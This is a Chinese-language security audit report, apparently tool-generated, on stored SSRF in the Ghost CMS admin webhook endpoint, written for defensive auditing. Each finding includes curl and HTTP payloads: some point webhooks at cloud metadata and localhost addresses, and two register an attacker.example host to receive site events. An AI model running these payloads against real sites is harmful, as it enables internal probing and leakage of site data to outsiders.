# 接口审计报告

## 1. 审计入口
- 审计函数：`api.webhooks.add`
- 路由/URL：`POST /ghost/api/admin/webhooks`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):340
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| JSON Body | `webhooks[0].event` | `frame.data` | 字符串 | 是 | 触发事件名 |
| JSON Body | `webhooks[0].target_url` | `frame.data` | URL 字符串 | 是 | 核心外联目标 |
| JSON Body | `webhooks[0].secret` | `frame.data` | 字符串 | 是 | 用于签名外发请求 |
| JSON Body | `webhooks[0].api_version` | `frame.data` | 字符串 | 是 | 影响元数据 |
| JSON Body | `webhooks[0].integration_id` | `frame.data` 或 serializer 注入 | 标识符 | 是 | session 模式可显式提供；integration 模式会被覆盖 |

## 3. 数据流分析
1. 路由定义位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):340：
   `router.post('/webhooks', mw.authAdminApi, http(api.webhooks.add));`
2. 请求先经过 `mw.authAdminApi` 完成后台鉴权。
3. endpoint 位于 [webhooks.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/webhooks.js)：
   - `permissions: true`
   - `query(frame) { return await webhooksService.add(frame.data, frame.options); }`
4. 输入校验位于 [validators/input/webhooks.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/webhooks.js)：
   - 若不是 integration 上下文，则要求显式提供 `integration_id`
   - integration 上下文下由 [serializers/input/webhooks.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/serializers/input/webhooks.js) 自动写入 `frame.data.webhooks[0].integration_id`
5. service 位于 [webhooks-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/webhooks/webhooks-service.js)：
   - 先按 `event + target_url` 检查重复
   - 然后调用 `WebhookModel.add(data.webhooks[0], options)` 存储 webhook
6. 创建接口本身不会立即外联，但它把 `target_url` 持久化为将来的服务端请求目标。
7. 真正的出站请求发生在 [webhook-trigger.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/webhooks/webhook-trigger.js)：
   - Ghost 某个事件触发时，`getAll(event)` 取出所有已注册 webhook
   - `trigger(event, model)` 对每个 webhook 构造 JSON payload
   - 若配置了 `secret`，附加 `X-Ghost-Signature`
   - 最后调用 `this.request(url, opts)` 向 `target_url` 发起 POST
8. 这里默认使用的是 `@tryghost/request`，而不是 `request-external`。
9. 因此该接口的数据流本质是：
   `POST /ghost/api/admin/webhooks` -> 持久化 `target_url` -> 后续业务事件发生 -> `WebhookTrigger.trigger()` -> `@tryghost/request(target_url, opts)`

## 4. 漏洞列表

### 漏洞 1: 用户可控 `target_url` 被持久化为后续服务端回调目标，形成存储型 SSRF 面
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  创建 webhook 时，调用方可以提供任意 `target_url`。Ghost 在后续事件触发时会对该地址发起服务端 POST，并携带事件 payload。当前静态代码路径中，这条外联链路使用 `@tryghost/request`，未显示采用 `request-external` 的私网与重定向阻断。因此这不是即时 SSRF，而是“持久化 SSRF sink”：攻击者先登记目标 URL，再等待任何匹配事件触发服务端请求。
- 漏洞触发数据流：
  `POST /ghost/api/admin/webhooks` -> `webhooksService.add()` -> `WebhookModel.add()` -> 数据库存储 `target_url` -> 后续事件 -> `WebhookTrigger.trigger()` -> `this.request(target_url, opts)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/webhooks HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "event": "post.added",
      "target_url": "http://169.254.169.254/latest/meta-data/",
      "secret": "test-secret",
      "integration_id": "<valid-integration-id>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"event":"post.added","target_url":"https://attacker.example/hook","secret":"test-secret","integration_id":"<valid-integration-id>"}]}' \
  https://example.com/ghost/api/admin/webhooks
```
若要验证 SSRF 风险，可把 `target_url` 换成内网或云元数据地址，然后再触发对应事件。
- 影响：
  可用于内网探测、访问内部 HTTP 服务、对第三方系统发起伪造请求，且因为是持久化配置，风险会持续存在。
- 利用前提：
  需要后台身份，并能提供有效 integration 归属；或者后台已被 XSS/凭证泄露接管。
- 现有防护：
  - 需要后台鉴权
  - 检查重复 `event + target_url`
  - 外键保证 `integration_id` 存在
- 绕过/失败原因分析：
  当前看到的是“创建合法、触发时出站”的设计，本身没有对目标主机的约束逻辑。

### 漏洞 2: 回调目标没有在创建时做主机白名单或私网限制，风险链路延续到所有后续事件
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  从本次审计覆盖的创建路径看，只校验了 `integration_id` 和重复项，没有看到针对 `target_url` 的目标范围限制。由于 webhook 是长期配置，一次写入后会在未来反复被触发，因此其安全要求应高于一次性 SSRF 接口。若目标指向内部控制面板、元数据服务或公司内部 webhook 接收器，Ghost 会长期向其发请求。
- 漏洞触发数据流：
  `frame.data.webhooks[0].target_url` -> `WebhookModel.add()` -> 持久化 -> 任意匹配事件 -> `WebhookTrigger.trigger()` -> 循环对每个 `target_url` 发起请求
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/webhooks HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "event": "member.added",
      "target_url": "http://127.0.0.1:2368/ghost/api/admin/site/",
      "integration_id": "<valid-integration-id>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"event":"member.added","target_url":"http://127.0.0.1:2368/ghost/api/admin/site/","integration_id":"<valid-integration-id>"}]}' \
  https://example.com/ghost/api/admin/webhooks
```
- 影响：
  这是长期、隐蔽且可重复的出站能力，价值高于一次性探测接口。
- 利用前提：
  同上。
- 现有防护：
  当前已审代码中未见到 host allowlist、协议限制、私网阻断或 DNS 校验。
- 绕过/失败原因分析：
  即便部分部署通过网络层限制出站，应用层仍缺少显式安全边界。

### 漏洞 3: 攻击者可把 Ghost 作为带签名的第三方回调发送器
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `WebhookTrigger.trigger()` 会把事件 payload 序列化为 JSON，并在配置了 `secret` 时增加 `X-Ghost-Signature`。这意味着攻击者一旦能创建 webhook，就可利用 Ghost 作为“可信来源”向外部系统持续发送结构化回调。即使不是打内网，也可被用于探测第三方系统、伪造集成流量或制造事件噪音。
- 漏洞触发数据流：
  创建 webhook -> 未来 `post.*` / `member.*` 等事件触发 -> 构造 payload -> 计算 `X-Ghost-Signature` -> `@tryghost/request(target_url, opts)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/webhooks HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "webhooks": [
    {
      "event": "post.published",
      "target_url": "https://attacker.example/collect",
      "secret": "ghost-signing-secret",
      "integration_id": "<valid-integration-id>"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"webhooks":[{"event":"post.published","target_url":"https://attacker.example/collect","secret":"ghost-signing-secret","integration_id":"<valid-integration-id>"}]}' \
  https://example.com/ghost/api/admin/webhooks
```
随后发布文章即可观察目标站点收到带 `X-Ghost-Signature` 的回调。
- 影响：
  可用于对外部系统施加高可信来源的回调流量，或把 Ghost 站点业务事件实时外发给攻击者。
- 利用前提：
  攻击者能创建 webhook 且能触发相应事件。
- 现有防护：
  依赖后台鉴权与集成归属控制。
- 绕过/失败原因分析：
  这里的核心不是绕过，而是“功能即能力”，缺少目标约束时会天然具有滥用空间。

## 5. 待验证点
- 需要继续追踪 `WebhookModel.add()` 的 schema，确认是否有 URL 协议限制，例如仅允许 `http/https`。
- 需要验证部署层是否通过防火墙、代理或 egress policy 限制 Ghost 对内网/本地地址的访问。
- 需要确认后台 UI 是否允许低权限 staff 创建 webhook，还是仅集成/管理员可用。

## 6. 结论
这是本批次里最危险的接口之一。它把调用方提供的 `target_url` 持久化为未来事件的服务端回调目标，形成存储型 SSRF 与外发能力。当前静态代码路径没有体现出 `request-external` 级别的外联防护，因此应按高风险接口处理。
